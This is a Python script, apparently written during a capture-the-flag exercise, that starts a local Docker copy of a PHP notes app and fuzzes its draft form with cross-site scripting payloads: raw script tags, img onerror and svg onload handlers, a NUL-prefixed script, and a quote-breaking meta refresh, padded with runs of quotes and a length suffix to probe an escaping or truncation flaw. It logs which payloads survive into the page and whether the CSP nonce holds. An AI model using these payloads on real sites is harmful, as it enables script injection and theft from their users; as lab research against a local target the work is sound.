#!/usr/bin/env python3
from __future__ import annotations

import collections
import html
import http.client
import json
import os
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
CHAL_ROOT = ROOT.parents[2]
BASE = "http://127.0.0.1:28080"
CONTAINER = "xdd-codex08-local"
JSON_OUT = ROOT / "78_self_overlap_markup_synthesis_probe.json"
TEXT_OUT = ROOT / "78_self_overlap_markup_synthesis_probe.out"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            try:
                body = res.read(800_000)
            except http.client.IncompleteRead as exc:
                body = exc.partial or b""
            return res.status, dict(res.headers), body
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(800_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def start_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    for name in ["xdd-codex08-addassoc", "xdd-codex08-dump", "xdd-codex08-liveness", "xdd-codex08-preload"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    env = os.environ.copy()
    env["APP_PORT"] = "28080"
    env["REVIEW_PORT"] = "28081"
    p = subprocess.run(
        ["bash", str(ROOT / "02_build_run_local_stack.sh")],
        cwd=str(CHAL_ROOT),
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=120,
    )
    if p.returncode != 0:
        raise RuntimeError(f"stack start failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(60):
        status, _headers, _body = req("/")
        if status == 200:
            return
        time.sleep(0.2)
    raise RuntimeError("local stack did not respond")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def create_note(name: bytes, memo: bytes = b"", slot: str = "codex78") -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def region(text: str, tag: str, cls: str | None = None) -> str:
    if tag == "h1":
        m = re.search(r"<h1>(.*?)</h1>", text, re.S | re.I)
        return m.group(1) if m else ""
    if cls:
        m = re.search(rf'<{tag}[^>]*class="{re.escape(cls)}"[^>]*>(.*?)</{tag}>', text, re.S | re.I)
        return m.group(1) if m else ""
    return ""


def active_markers(s: str) -> list[str]:
    markers = []
    for pat in [
        r"<script\b",
        r"<img\b",
        r"<svg\b",
        r"<meta\b",
        r"<iframe\b",
        r"<object\b",
        r"\bon\w+\s*=",
        r"javascript:",
        r"<base\b",
    ]:
        if re.search(pat, s, re.I):
            markers.append(pat)
    return markers


def build_cases() -> list[tuple[str, bytes]]:
    tails = {
        "raw_script": b"<script>C78</script>",
        "raw_img": b"<img src=x onerror=C78>",
        "entity_script": b"&lt;script&gt;C78&lt;/script&gt;",
        "mixed_amp": b"&&&&<svg/onload=C78>",
        "nul_script": b"\x00<script>C78</script>",
        "quote_break": b"'\"><meta http-equiv=refresh content=0;url=/drop.php?slot=c78>",
    }
    prefixes = [64, 80, 96, 104, 106, 107, 108, 110, 112, 120, 160, 224, 320, 384, 448, 500]
    cases: list[tuple[str, bytes]] = []
    for q in prefixes:
        for tname, tail in tails.items():
            if q + len(tail) <= 520:
                cases.append((f"q{q:03d}_{tname}", b"'" * q + tail))
            if q + len(tail) + 2 <= 520:
                cases.append((f"q{q:03d}_{tname}_len1800", b"'" * q + tail + (0x1800).to_bytes(2, "little")))
    return cases


def main() -> int:
    start_stack()
    try:
        results = []
        for idx, (label, name) in enumerate(build_cases()):
            loc = create_note(name, b"", f"codex78-{idx}")
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": "CARRY78"}), timeout=6)
            text = body.decode("utf-8", "replace")
            h1 = region(text, "h1")
            memo = region(text, "section", "memo")
            h1_decoded = html.unescape(h1)
            interesting = (
                status != 200
                or active_markers(h1)
                or active_markers(memo)
                or "<script" in h1_decoded.lower()
                or "<img" in h1_decoded.lower()
                or "Content-Security-Policy" in text
                or not re.search(r"script-src 'nonce-[0-9a-f]{32}'", headers.get("Content-Security-Policy", ""))
            )
            results.append(
                {
                    "label": label,
                    "raw_len": len(name),
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", headers.get("Content-Security-Policy", ""))),
                    "body_len": len(body),
                    "h1_len": len(h1),
                    "h1_amp039_count": h1.count("&#039;"),
                    "h1_raw_markers": active_markers(h1),
                    "memo_raw_markers": active_markers(memo),
                    "decoded_h1_has_active_text": "<script" in h1_decoded.lower() or "<img" in h1_decoded.lower(),
                    "h1_prefix": h1[:240],
                    "interesting": bool(interesting),
                }
            )
    finally:
        stop_stack()

    interesting = [r for r in results if r["interesting"]]
    summary = {
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "interesting_count": len(interesting),
        "interesting": interesting,
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# self-overlap markup synthesis probe",
        f"case_count={summary['case_count']} status_counts={summary['status_counts']} interesting_count={summary['interesting_count']}",
    ]
    for r in interesting[:80]:
        lines.append(
            f"{r['label']}: status={r['status']} normal_nonce={r['normal_nonce']} "
            f"h1_len={r['h1_len']} amp039={r['h1_amp039_count']} "
            f"h1_markers={r['h1_raw_markers']} memo_markers={r['memo_raw_markers']} "
            f"decoded_active={r['decoded_h1_has_active_text']} err={r['error']} prefix={r['h1_prefix']!r}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
